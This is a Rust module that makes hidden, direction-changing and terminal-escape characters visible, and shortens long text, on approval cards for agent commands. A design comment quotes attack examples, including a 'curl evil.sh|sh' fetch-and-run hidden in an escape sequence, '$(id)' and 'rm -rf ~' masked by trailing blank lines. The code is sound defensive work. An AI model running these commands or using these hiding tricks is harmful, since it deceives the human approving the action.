//! Security pass for text shown on approval surfaces (commands, file paths, tool arguments,
//! titles, reasons and button labels).
//!
//! Replaces every invisible, direction-changing, control, unusual-space and terminal escape
//! character with a visible labelled marker (such as `⟨U+202E RLO⟩` or `⟨U+001B ESC⟩`), and
//! shortens very long text to its start plus end with an explicit `⟨… N characters hidden …⟩` gap
//! so the user sees both ends of what they approve and can open the whole text in place.
//!
//! Approve/deny RPC payloads and clipboard copy always use the untouched original text from
//! `ChatState`; this module produces display projections only.
//!
//! CDXC:SessionChat 2026-11-29 WHY: Three rules a security review of the first version asked for, which the code below must keep. (1) A marker stands for characters that draw nothing or move the cursor, and for nothing else: every printable character of the original stays ordinary text, so an escape sequence is marked at its ESC only (`ESC ] ;curl evil.sh|sh; BEL` used to draw the command inside the marker's chip, and `ESC [ ; $(id)` split `$(id)` across chip and text). (2) Nothing a command can type looks like a marker or a gap: the two brackets every marker and gap is written in (U+27E8, U+27E9) are themselves marked when they come from the text. (3) Shortening never lets blank space or invisible characters stand in for an end: blank characters and markers at the very end are counted in a gap of their own and the end shown is the last drawn text that is there (`echo ok`, `rm -rf ~`, then seven blank lines used to show an empty end, and about 46 alternating zero-width characters, which a run's count does not collapse, filled the end and pushed the real end into the gap). (4) Where gxserver cut the text before it reached the chat, its count line is a gap of its own that no command can type, and the gap around it counts what gxserver left out too (a 100,047 character command showed "2832 characters hidden" while 98,847 were hidden).

use serde::{Deserialize, Serialize};
use serde_json::{json, Value};

/// Ordinary visible text inside an approval display.
pub const SPAN_TEXT: &str = "text";
/// A labelled marker replacing an invisible, bidi, control, or escape character.
pub const SPAN_MARKER: &str = "marker";
/// The `⟨… N characters hidden …⟩` gap between the start and end of shortened text, and the
/// `⟨… N blank lines at the end …⟩` gap after it.
pub const SPAN_GAP: &str = "gap";

/// Text longer than this many characters, or with more than [`SHORTEN_MAX_LINES`] lines, is
/// shortened to start + gap + end in its default preview.
///
/// CDXC:SessionChat 2026-11-29 WHY: The first version shortened above 280 characters or 6 lines to 3 + 2 lines, which hid the middle of ordinary multi-line commands that the cards used to show whole in a scroll box. The review's numbers: only above about 20 lines or 1,500 characters.
const SHORTEN_MAX_CHARS: usize = 1_500;
const SHORTEN_MAX_LINES: usize = 20;
/// Most drawn characters kept at the start and at the end of shortened text.
const HEAD_CHARS: usize = 600;
const TAIL_CHARS: usize = 600;
/// Most lines kept at the start and at the end when shortening by lines.
const HEAD_LINES: usize = 8;
const TAIL_LINES: usize = 6;
/// A single-line middle shorter than this is not worth a gap.
const MIN_OMITTED_CHARS: usize = 24;

fn is_zero(value: &usize) -> bool {
    *value == 0
}

/// One styled run of approval display text.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalTextSpan {
    /// `"text"`, `"marker"`, or `"gap"`.
    pub kind: String,
    pub text: String,
}

/// Processed display representation of one approval field (command, path, arguments, reason, etc.).
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalDisplay {
    /// Start + gap + end spans when shortened; absent when the full text is shown directly.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub short: Option<Vec<ApprovalTextSpan>>,
    /// Full text with every hidden/bidi/control/escape character replaced by a `"marker"` span.
    pub full: Vec<ApprovalTextSpan>,
    /// True when at least one hidden/bidi/control/escape character was replaced.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub has_hidden: bool,
    /// Number of original characters `full` shows as markers.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub hidden_count: usize,
    /// Number of original characters omitted in `short` (`0` when not shortened).
    #[serde(default, skip_serializing_if = "is_zero")]
    pub omitted_chars: usize,
    /// Plain-text flattening of `short` (or `full` when not shortened), for tooltips/a11y/fallback.
    pub preview_text: String,
    /// Plain-text flattening of `full`, for expanded fallbacks.
    pub full_text: String,
}

/// Display projections for a hook approval card (`prompt.kind == "approval"`), carried on
/// `questionCard.approvalDisplay` while `prompt.summary` keeps the exact original text.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ApprovalCardDisplay {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command: Option<ApprovalDisplay>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub detail: Option<ApprovalDisplay>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<ApprovalDisplay>,
    /// What gxserver left out of the command before it reached the card, said under it
    /// ([`server_cut_note`]).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub command_cut: Option<String>,
}

/// Which characters a field marks.
///
/// CDXC:SessionChat 2026-11-29 WHY: Marking everything everywhere put markers on the no-break spaces of French, the full-width space of Japanese, the joiners of Persian and Indic words and every emoji's selector in titles and reasons, which teaches people to ignore markers. What will run (a command, a path, a tool's arguments, an answer's label) keeps every marker; what an agent says about it (a title, a reason, where it comes from) keeps the ones that can hide or reorder text: controls, direction changes, zero-width, tag and filler characters.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Tier {
    /// Commands, paths, arguments and answer labels: every marker.
    Code,
    /// Titles, reasons and sources: unusual spaces stay spaces, and a joiner or selector that
    /// sits inside a word or an emoji stays part of it.
    Prose,
}

/// One drawn piece of the text: a character, or a marker standing for one or more of the same.
struct Token {
    /// The character itself, for ordinary text.
    ch: char,
    /// The marker's name (`U+200B ZWSP`), for a marker.
    marker: Option<String>,
    /// How many original characters this piece stands for (a run of one marker counts them all;
    /// for gxserver's cut, the characters it left out).
    orig_chars: usize,
    /// gxserver's own cut of the text ([`ServerCut`]): drawn as a gap, never as text.
    cut: bool,
}

impl Token {
    fn is_marker(&self) -> bool {
        self.marker.is_some()
    }

    fn is_newline(&self) -> bool {
        self.marker.is_none() && !self.cut && self.ch == '\n'
    }

    /// A space, tab or line break: text that draws nothing.
    fn is_blank(&self) -> bool {
        self.marker.is_none() && !self.cut && matches!(self.ch, ' ' | '\t' | '\n')
    }

    fn text(ch: char) -> Self {
        Token {
            ch,
            marker: None,
            orig_chars: 1,
            cut: false,
        }
    }

    /// How many characters it takes on screen.
    fn drawn_chars(&self) -> usize {
        if self.cut || self.marker.is_some() {
            self.display().chars().count()
        } else {
            1
        }
    }

    fn display(&self) -> String {
        if self.cut {
            return marker("\u{2026} left out by the computer \u{2026}");
        }
        match &self.marker {
            // A run of the same marker is one marker with its count, so a flood of one invisible
            // character costs one marker to draw and to send.
            Some(name) if self.orig_chars > 1 => {
                marker(&format!("{name} \u{d7}{}", self.orig_chars))
            }
            Some(name) => marker(name),
            None => self.ch.to_string(),
        }
    }
}

/// Inspects `raw` text that will run or be acted on (a command, a path, a tool's arguments),
/// replacing every hidden, bidi, control, unusual-space and escape character with a labelled
/// marker, and optionally shortening very long text to start + `⟨… N characters hidden …⟩` + end.
pub fn inspect(raw: &str, shorten: bool) -> ApprovalDisplay {
    inspect_tier(raw, shorten, Tier::Code, None)
}

/// Where gxserver cut a text before it reached the chat: the line it put in place of what it left
/// out (`… 96047 characters not shown …`, server/src/session_chat_approval_cut.rs) starts at
/// character `at`, and stands for `omitted_chars` characters (0 when gxserver counted lines).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ServerCut {
    pub at: usize,
    pub omitted_chars: usize,
}

impl ServerCut {
    /// The cut of a hook approval's summary (`summaryCutAt`, `summaryOmittedChars` on the prompt).
    pub fn of_summary(prompt: &Value) -> Option<Self> {
        Self::read(prompt, "summaryCutAt", "summaryOmittedChars")
    }

    /// The cut of a Claude permission panel's command (`contentCutAt` on its `permissionRequest`),
    /// in the content as the card draws it: with its leading blanks trimmed.
    pub fn of_permission_content(request: &Value) -> Option<Self> {
        let leading = request
            .get("content")
            .and_then(Value::as_str)
            .map_or(0, |raw| {
                raw.chars().count() - raw.trim_start().chars().count()
            });
        let cut = Self::read(request, "contentCutAt", "")?;
        Some(ServerCut {
            at: cut.at.checked_sub(leading)?,
            ..cut
        })
    }

    fn read(value: &Value, at: &str, omitted: &str) -> Option<Self> {
        let at = usize::try_from(value.get(at)?.as_u64()?).ok()?;
        let omitted_chars = value
            .get(omitted)
            .and_then(Value::as_u64)
            .and_then(|count| usize::try_from(count).ok())
            .unwrap_or(0);
        Some(ServerCut { at, omitted_chars })
    }
}

/// [`inspect`] for text gxserver may have cut ([`ServerCut`]): its count line becomes a gap that
/// no command can type, and a shortened view's gap counts what gxserver left out as well.
pub fn inspect_cut(raw: &str, shorten: bool, cut: Option<ServerCut>) -> ApprovalDisplay {
    inspect_tier(raw, shorten, Tier::Code, cut)
}

/// The line under a command that says gxserver left part of it out, or `None` when it did not or
/// counted lines (the permission card says those itself).
pub fn server_cut_note(cut: Option<ServerCut>) -> Option<String> {
    let cut = cut.filter(|cut| cut.omitted_chars > 0)?;
    Some(format!(
        "The computer left out {}. Copy gives the shortened text.",
        count_words(cut.omitted_chars, "character", "characters")
    ))
}

/// Inspects `raw` text an agent wrote about what it asks (a title, a reason, where it comes
/// from): the markers that can hide or reorder text, never shortened.
pub fn inspect_prose(raw: &str) -> ApprovalDisplay {
    inspect_tier(raw, false, Tier::Prose, None)
}

fn inspect_tier(raw: &str, shorten: bool, tier: Tier, cut: Option<ServerCut>) -> ApprovalDisplay {
    let tokens = tokenize(raw, tier, cut);
    let hidden_count: usize = tokens
        .iter()
        .filter(|t| t.is_marker())
        .map(|t| t.orig_chars)
        .sum();
    let full = merge_tokens(&tokens);
    let full_text = flatten_spans(&full);

    let (short, omitted_chars) = if shorten {
        shorten_tokens(&tokens)
    } else {
        (None, 0)
    };
    let preview_text = short
        .as_deref()
        .map(flatten_spans)
        .unwrap_or_else(|| full_text.clone());

    ApprovalDisplay {
        short,
        full,
        has_hidden: hidden_count > 0,
        hidden_count,
        omitted_chars,
        preview_text,
        full_text,
    }
}

/// `raw` as one string with every marker written out (no shortening), for the places that draw a
/// plain string: an answer's label, a tooltip, a settled row.
pub fn plain_visible(raw: &str) -> String {
    if !raw.chars().any(needs_a_look) {
        return raw.to_string();
    }
    inspect_tier(raw, false, Tier::Code, None).full_text
}

/// [`plain_visible`] for text an agent wrote about what it asks ([`inspect_prose`]).
pub fn plain_visible_prose(raw: &str) -> String {
    if !raw.chars().any(needs_a_look) {
        return raw.to_string();
    }
    inspect_tier(raw, false, Tier::Prose, None).full_text
}

/// Whether a character could be marked at all: anything outside printable ASCII, tab and newline.
fn needs_a_look(ch: char) -> bool {
    !(matches!(ch, '\t' | '\n') || (' '..='~').contains(&ch))
}

/// `text` as Markdown that draws as exactly those characters: every ASCII punctuation mark
/// escaped, and each line's leading blanks dropped (four of them would start a code block). For
/// an agent's words placed in text a Markdown view draws, after [`plain_visible`] made their
/// hidden characters visible.
pub fn markdown_plain(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + text.len() / 8);
    for (index, line) in text.lines().enumerate() {
        if index > 0 {
            out.push('\n');
        }
        for ch in line.trim_start_matches([' ', '\t']).chars() {
            if ch.is_ascii_punctuation() {
                out.push('\\');
            }
            out.push(ch);
        }
    }
    out
}

/// `text` as a Markdown code block that no line of it can close: its fence is one backtick
/// longer than the longest run of backticks in the text (three at least). For a command placed in
/// text a Markdown view draws, after [`plain_visible`] made its hidden characters visible.
pub fn markdown_fenced(text: &str) -> String {
    let mut longest = 0usize;
    let mut run = 0usize;
    for ch in text.chars() {
        run = if ch == '`' { run + 1 } else { 0 };
        longest = longest.max(run);
    }
    let fence = "`".repeat((longest + 1).max(3));
    format!("{fence}\n{text}\n{fence}")
}

/// Convenience wrapper returning [`inspect`] serialized as JSON.
pub fn inspect_value(raw: &str, shorten: bool) -> Value {
    json!(inspect(raw, shorten))
}

fn flatten_spans(spans: &[ApprovalTextSpan]) -> String {
    let mut out = String::new();
    for span in spans {
        out.push_str(&span.text);
    }
    out
}

fn merge_tokens(tokens: &[Token]) -> Vec<ApprovalTextSpan> {
    let mut spans: Vec<ApprovalTextSpan> = Vec::new();
    for token in tokens {
        if token.cut {
            push_gap_span(&mut spans, token.display());
        } else if token.is_marker() {
            spans.push(ApprovalTextSpan {
                kind: SPAN_MARKER.to_string(),
                text: token.display(),
            });
        } else if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
            last.text.push(token.ch);
        } else {
            spans.push(ApprovalTextSpan {
                kind: SPAN_TEXT.to_string(),
                text: token.ch.to_string(),
            });
        }
    }
    spans
}

fn push_text_span(spans: &mut Vec<ApprovalTextSpan>, text: &str) {
    if text.is_empty() {
        return;
    }
    if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
        last.text.push_str(text);
    } else {
        spans.push(ApprovalTextSpan {
            kind: SPAN_TEXT.to_string(),
            text: text.to_string(),
        });
    }
}

fn push_gap_span(spans: &mut Vec<ApprovalTextSpan>, label: String) {
    spans.push(ApprovalTextSpan {
        kind: SPAN_GAP.to_string(),
        text: label,
    });
}

fn count_words(count: usize, one: &str, many: &str) -> String {
    format!("{count} {}", if count == 1 { one } else { many })
}

/// The gap that stands for the hidden middle. Written in the marker brackets, which text cannot
/// contain unmarked, so a command cannot spell a gap of its own.
fn middle_gap_label(omitted: &[Token]) -> String {
    let chars: usize = omitted.iter().map(|t| t.orig_chars).sum();
    let hidden: usize = omitted
        .iter()
        .filter(|t| t.is_marker())
        .map(|t| t.orig_chars)
        .sum();
    let chars = count_words(chars, "character", "characters");
    if hidden > 0 {
        marker(&format!(
            "\u{2026} {chars} hidden ({hidden} invisible/control) \u{2026}"
        ))
    } else {
        marker(&format!("\u{2026} {chars} hidden \u{2026}"))
    }
}

/// The gap that stands for blank characters cut from the very end.
fn trailing_gap_label(trailing: &[Token]) -> String {
    let lines = trailing.iter().filter(|t| t.is_newline()).count();
    let blanks = trailing.iter().filter(|t| t.is_blank()).count();
    let hidden: usize = trailing
        .iter()
        .filter(|t| t.is_marker())
        .map(|t| t.orig_chars)
        .sum();
    let mut words = Vec::new();
    if lines > 0 {
        words.push(count_words(lines, "blank line", "blank lines"));
    } else if blanks > 0 {
        words.push(count_words(blanks, "blank character", "blank characters"));
    }
    if hidden > 0 {
        words.push(count_words(
            hidden,
            "invisible/control character",
            "invisible/control characters",
        ));
    }
    marker(&format!(
        "\u{2026} {} at the end \u{2026}",
        words.join(" and ")
    ))
}

fn line_count(tokens: &[Token]) -> usize {
    tokens.iter().filter(|t| t.is_newline()).count() + 1
}

fn shorten_tokens(tokens: &[Token]) -> (Option<Vec<ApprovalTextSpan>>, usize) {
    let total_chars: usize = tokens.iter().map(|t| t.orig_chars).sum();
    if total_chars <= SHORTEN_MAX_CHARS && line_count(tokens) <= SHORTEN_MAX_LINES {
        return (None, 0);
    }

    // Blank characters and markers at the very end are not an end worth showing: they are counted
    // in a gap of their own, and the end is chosen from the drawn text before them.
    let mut content_end = tokens.len();
    while content_end > 0
        && (tokens[content_end - 1].is_blank() || tokens[content_end - 1].is_marker())
    {
        content_end -= 1;
    }
    if tokens.len() - content_end < 2 {
        content_end = tokens.len();
    }
    let (body, trailing) = tokens.split_at(content_end);
    let trailing_chars: usize = trailing.iter().map(|t| t.orig_chars).sum();
    let finish = |mut spans: Vec<ApprovalTextSpan>, omitted: usize| {
        if !trailing.is_empty() {
            push_text_span(&mut spans, "\n");
            push_gap_span(&mut spans, trailing_gap_label(trailing));
        }
        (Some(spans), omitted + trailing_chars)
    };

    let body_chars: usize = body.iter().map(|t| t.orig_chars).sum();
    let body_lines = line_count(body);
    if body_chars <= SHORTEN_MAX_CHARS && body_lines <= SHORTEN_MAX_LINES {
        return if trailing.is_empty() {
            (None, 0)
        } else {
            finish(merge_tokens(body), 0)
        };
    }

    let multiline_cut = body_lines > SHORTEN_MAX_LINES;

    // The start: up to HEAD_CHARS drawn characters (and HEAD_LINES lines when cutting by lines).
    let mut head_end = 0usize;
    let mut head_chars = 0usize;
    let mut head_lines = 1usize;
    let mut head_cut_at_line = false;
    while head_end < body.len() {
        let token = &body[head_end];
        if multiline_cut && token.is_newline() && head_lines >= HEAD_LINES {
            head_cut_at_line = true;
            break;
        }
        if head_end > 0 && head_chars + token.drawn_chars() > HEAD_CHARS {
            break;
        }
        head_chars += token.drawn_chars();
        if token.is_newline() {
            head_lines += 1;
        }
        head_end += 1;
    }

    // The end: up to TAIL_CHARS drawn characters (and TAIL_LINES lines when cutting by lines).
    let mut tail_start = body.len();
    let mut tail_chars = 0usize;
    let mut tail_lines = 1usize;
    let mut tail_cut_at_line = false;
    while tail_start > head_end {
        let token = &body[tail_start - 1];
        if multiline_cut && token.is_newline() && tail_lines >= TAIL_LINES {
            tail_cut_at_line = true;
            break;
        }
        if tail_start < body.len() && tail_chars + token.drawn_chars() > TAIL_CHARS {
            break;
        }
        tail_chars += token.drawn_chars();
        if token.is_newline() {
            tail_lines += 1;
        }
        tail_start -= 1;
    }

    let omitted = &body[head_end..tail_start];
    let omitted_chars: usize = omitted.iter().map(|t| t.orig_chars).sum();
    // What opening the whole text shows: gxserver's cut stays a gap there too.
    let revealed_chars: usize = omitted
        .iter()
        .filter(|t| !t.cut)
        .map(|t| t.orig_chars)
        .sum();
    if omitted_chars == 0 || (!multiline_cut && omitted_chars < MIN_OMITTED_CHARS) {
        return if trailing.is_empty() {
            (None, 0)
        } else {
            finish(merge_tokens(body), 0)
        };
    }

    // The gap takes the place of the line breaks it is cut at, so they are not drawn twice.
    let own_line_gap = head_cut_at_line || tail_cut_at_line;
    let mut spans = merge_tokens(&body[..head_end]);
    if own_line_gap {
        if let Some(last) = spans.last_mut().filter(|s| s.kind == SPAN_TEXT) {
            while last.text.ends_with('\n') {
                last.text.pop();
            }
        }
        push_text_span(&mut spans, "\n");
        push_gap_span(&mut spans, middle_gap_label(omitted));
        push_text_span(&mut spans, "\n");
    } else {
        push_text_span(&mut spans, " ");
        push_gap_span(&mut spans, middle_gap_label(omitted));
        push_text_span(&mut spans, " ");
    }

    let mut tail_spans = merge_tokens(&body[tail_start..]);
    if own_line_gap {
        if let Some(first) = tail_spans.first_mut().filter(|s| s.kind == SPAN_TEXT) {
            let trimmed = first.text.trim_start_matches('\n');
            if trimmed.len() != first.text.len() {
                first.text = trimmed.to_string();
            }
        }
    }
    for span in tail_spans {
        if span.kind == SPAN_TEXT {
            push_text_span(&mut spans, &span.text);
        } else {
            spans.push(span);
        }
    }

    finish(spans, revealed_chars)
}

/// The character range of gxserver's count line in `chars`, when `cut` points at one: it starts
/// with `…`, ends with `…` before the next line break, and sits on a line of its own.
fn cut_range(chars: &[char], cut: Option<ServerCut>) -> Option<(usize, usize)> {
    let at = cut?.at;
    if chars.get(at) != Some(&'\u{2026}') || (at > 0 && chars[at - 1] != '\n') {
        return None;
    }
    let end = chars[at..]
        .iter()
        .position(|&ch| ch == '\n')
        .map_or(chars.len(), |offset| at + offset);
    (end > at + 1 && chars[end - 1] == '\u{2026}').then_some((at, end))
}

fn tokenize(raw: &str, tier: Tier, cut: Option<ServerCut>) -> Vec<Token> {
    let chars: Vec<char> = raw.chars().collect();
    let mut tokens: Vec<Token> = Vec::with_capacity(chars.len());
    let cut_range = cut_range(&chars, cut);
    for (index, &ch) in chars.iter().enumerate() {
        if let Some((start, end)) = cut_range {
            if index == start {
                tokens.push(Token {
                    ch,
                    marker: None,
                    orig_chars: cut.map_or(0, |cut| cut.omitted_chars),
                    cut: true,
                });
            }
            if (start..end).contains(&index) {
                continue;
            }
        }
        let name = marker_name(ch).filter(|_| {
            tier == Tier::Code
                || !prose_keeps(
                    ch,
                    index.checked_sub(1).map(|before| chars[before]),
                    chars.get(index + 1).copied(),
                )
        });
        match name {
            Some(name) => match tokens.last_mut() {
                Some(last) if last.marker.as_deref() == Some(name.as_str()) => {
                    last.orig_chars += 1;
                }
                _ => tokens.push(Token {
                    ch,
                    marker: Some(name),
                    orig_chars: 1,
                    cut: false,
                }),
            },
            None => tokens.push(Token::text(ch)),
        }
    }
    tokens
}

fn marker(inner: &str) -> String {
    format!("\u{27E8}{inner}\u{27E9}")
}

fn codepoint_name(ch: char, name: &str) -> String {
    format!("U+{:04X} {name}", ch as u32)
}

/// A space that is not the ASCII one but draws as a space.
fn is_unusual_space(cp: u32) -> bool {
    matches!(
        cp,
        0x00A0 | 0x1680 | 0x2000..=0x200A | 0x202F | 0x205F | 0x3000
    )
}

/// A character a word or an emoji can be joined to: not ASCII, and drawn (or the emoji selector
/// a joiner follows in a sequence such as a heart on fire).
fn joins(ch: char) -> bool {
    !ch.is_ascii() && (marker_name(ch).is_none() || matches!(ch as u32, 0xFE0E | 0xFE0F))
}

/// Whether a marked character stays as it is in a title, reason or source ([`Tier::Prose`]).
fn prose_keeps(ch: char, before: Option<char>, after: Option<char>) -> bool {
    let cp = ch as u32;
    if is_unusual_space(cp) {
        return true;
    }
    match cp {
        // A joiner inside a word (Persian, Indic scripts) or an emoji sequence.
        0x200C | 0x200D => before.is_some_and(joins) && after.is_some_and(joins),
        // A selector on the character it styles (an emoji, a CJK variant, a keycap).
        0xFE00..=0xFE0F => {
            before.is_some_and(|before| !before.is_ascii() && marker_name(before).is_none())
                || after == Some('\u{20E3}')
        }
        _ => false,
    }
}

/// The name of the marker for a character that can hide, spoof, reorder or control approval
/// text; `None` for ordinary visible characters, tab and newline.
fn marker_name(ch: char) -> Option<String> {
    let cp = ch as u32;
    // Ordinary tab and newline stay; every other C0 control, DEL and the C1 controls are marked.
    if ch == '\t' || ch == '\n' {
        return None;
    }
    if cp <= 0x1F {
        let name = match cp {
            0x00 => "NUL",
            0x01 => "SOH",
            0x02 => "STX",
            0x03 => "ETX",
            0x04 => "EOT",
            0x05 => "ENQ",
            0x06 => "ACK",
            0x07 => "BEL",
            0x08 => "BS",
            0x0B => "VT",
            0x0C => "FF",
            0x0D => "CR",
            0x0E => "SO",
            0x0F => "SI",
            0x10 => "DLE",
            0x11 => "DC1",
            0x12 => "DC2",
            0x13 => "DC3",
            0x14 => "DC4",
            0x15 => "NAK",
            0x16 => "SYN",
            0x17 => "ETB",
            0x18 => "CAN",
            0x19 => "EM",
            0x1A => "SUB",
            // The start of every 7-bit terminal escape sequence. Only the ESC is marked: what
            // follows it is printable and stays text.
            0x1B => "ESC",
            0x1C => "FS",
            0x1D => "GS",
            0x1E => "RS",
            0x1F => "US",
            _ => unreachable!(),
        };
        return Some(codepoint_name(ch, name));
    }
    if cp == 0x7F {
        return Some(codepoint_name(ch, "DEL"));
    }
    if (0x80..=0x9F).contains(&cp) {
        let name = match cp {
            0x80 => "PAD",
            0x81 => "HOP",
            0x82 => "BPH",
            0x83 => "NBH",
            0x84 => "IND",
            0x85 => "NEL",
            0x86 => "SSA",
            0x87 => "ESA",
            0x88 => "HTS",
            0x89 => "HTJ",
            0x8A => "VTS",
            0x8B => "PLD",
            0x8C => "PLU",
            0x8D => "RI",
            0x8E => "SS2",
            0x8F => "SS3",
            0x90 => "DCS",
            0x91 => "PU1",
            0x92 => "PU2",
            0x93 => "STS",
            0x94 => "CCH",
            0x95 => "MW",
            0x96 => "SPA",
            0x97 => "EPA",
            0x98 => "SOS",
            0x99 => "SGCI",
            0x9A => "SCI",
            0x9B => "CSI",
            0x9C => "ST",
            0x9D => "OSC",
            0x9E => "PM",
            0x9F => "APC",
            _ => unreachable!(),
        };
        return Some(codepoint_name(ch, name));
    }

    // Fast path for ordinary printable ASCII (`0x20..=0x7E`).
    if cp < 0xA0 {
        return None;
    }

    // Named bidi controls, zero-width/format chars, unusual spaces, and invisible fillers.
    let named = match cp {
        // Unusual / non-ASCII spaces and invisible line/paragraph separators.
        0x00A0 => Some("NBSP"),
        0x1680 => Some("OSPM"),
        0x2000 => Some("NQSP"),
        0x2001 => Some("MQSP"),
        0x2002 => Some("ENSP"),
        0x2003 => Some("EMSP"),
        0x2004 => Some("3/MSP"),
        0x2005 => Some("4/MSP"),
        0x2006 => Some("6/MSP"),
        0x2007 => Some("FSP"),
        0x2008 => Some("PSP"),
        0x2009 => Some("THSP"),
        0x200A => Some("HSP"),
        0x2028 => Some("LS"),
        0x2029 => Some("PS"),
        0x202F => Some("NNBSP"),
        0x205F => Some("MMSP"),
        0x2800 => Some("BRAILLE BLANK"),
        0x3000 => Some("IDSP"),

        // Bidirectional (direction-changing) format characters (Trojan Source / spoofing).
        0x061C => Some("ALM"),
        0x200E => Some("LRM"),
        0x200F => Some("RLM"),
        0x202A => Some("LRE"),
        0x202B => Some("RLE"),
        0x202C => Some("PDF"),
        0x202D => Some("LRO"),
        0x202E => Some("RLO"),
        0x2066 => Some("LRI"),
        0x2067 => Some("RLI"),
        0x2068 => Some("FSI"),
        0x2069 => Some("PDI"),

        // Zero-width, soft hyphen, BOM, joiners, fillers, and deprecated format controls.
        0x00AD => Some("SHY"),
        0x034F => Some("CGJ"),
        0x115F => Some("HCF"),
        0x1160 => Some("HJF"),
        0x17B4 => Some("KVAQ"),
        0x17B5 => Some("KVAA"),
        0x180B => Some("FVS1"),
        0x180C => Some("FVS2"),
        0x180D => Some("FVS3"),
        0x180E => Some("MVS"),
        0x180F => Some("FVS4"),
        0x200B => Some("ZWSP"),
        0x200C => Some("ZWNJ"),
        0x200D => Some("ZWJ"),
        0x2060 => Some("WJ"),
        0x2061 => Some("FA"),
        0x2062 => Some("IT"),
        0x2063 => Some("IS"),
        0x2064 => Some("IP"),
        0x206A => Some("ISS"),
        0x206B => Some("ASS"),
        0x206C => Some("IAFS"),
        0x206D => Some("AAFS"),
        0x206E => Some("NADS"),
        0x206F => Some("NODS"),
        0x3164 => Some("HF"),
        0xFEFF => Some("BOM"),
        0xFFA0 => Some("HWHF"),
        // Unassigned code points that fonts draw as nothing (Default_Ignorable_Code_Point).
        0x2065 | 0xFFF0..=0xFFF8 => Some("INVISIBLE"),
        0xFFF9 => Some("IAA"),
        0xFFFA => Some("IAS"),
        0xFFFB => Some("IAT"),
        0xFFFC => Some("OBJ"),

        // The brackets a marker and a gap are written in: marked when the text itself holds
        // them, so nothing in the text can pass for a marker or a gap.
        0x27E8 | 0x27E9 => Some("BRACKET"),

        // Private-use characters: a font draws its own picture for one or nothing at all, and
        // U+E000 is the mark the chat's Markdown reads a code block's Run button from
        // (apps/desktop/src/app/native_chat/code_block.rs).
        0xE000..=0xF8FF | 0xF0000..=0xFFFFD | 0x100000..=0x10FFFD => Some("PRIVATE USE"),

        // Remaining Unicode Format (Cf) characters across Arabic, Syriac, Kaithi, Egyptian,
        // Shorthand, and Musical blocks.
        0x0600..=0x0605
        | 0x06DD
        | 0x070F
        | 0x0890..=0x0891
        | 0x08E2
        | 0x110BD
        | 0x110CD
        | 0x13430..=0x1343F
        | 0x1BCA0..=0x1BCA3
        | 0x1D173..=0x1D17A => Some("CF"),

        // Unicode noncharacters.
        0xFDD0..=0xFDEF => Some("NONCHAR"),
        _ if (cp & 0xFFFE) == 0xFFFE => Some("NONCHAR"),
        _ => None,
    };
    if let Some(name) = named {
        return Some(codepoint_name(ch, name));
    }

    // Variation selectors (U+FE00..=U+FE0F and U+E0100..=U+E01EF).
    if (0xFE00..=0xFE0F).contains(&cp) {
        return Some(codepoint_name(ch, &format!("VS{}", cp - 0xFE00 + 1)));
    }
    if (0xE0100..=0xE01EF).contains(&cp) {
        return Some(codepoint_name(ch, &format!("VS{}", cp - 0xE0100 + 17)));
    }

    // Unicode Tags block (U+E0000..=U+E007F): invisible ASCII tag smuggling.
    if (0xE0000..=0xE007F).contains(&cp) {
        if cp == 0xE0001 {
            return Some(codepoint_name(ch, "LANG TAG"));
        }
        if cp == 0xE007F {
            return Some(codepoint_name(ch, "CANCEL TAG"));
        }
        if (0xE0020..=0xE007E).contains(&cp) {
            let ascii = (cp - 0xE0000) as u8 as char;
            return Some(codepoint_name(ch, &format!("TAG '{ascii}'")));
        }
        return Some(codepoint_name(ch, "TAG"));
    }

    // The rest of U+E0000..=U+E0FFF: unassigned, and drawn as nothing by fonts
    // (Default_Ignorable_Code_Point), so 3,600 more invisible values that could carry data.
    if (0xE0000..=0xE0FFF).contains(&cp) {
        return Some(codepoint_name(ch, "INVISIBLE"));
    }

    None
}
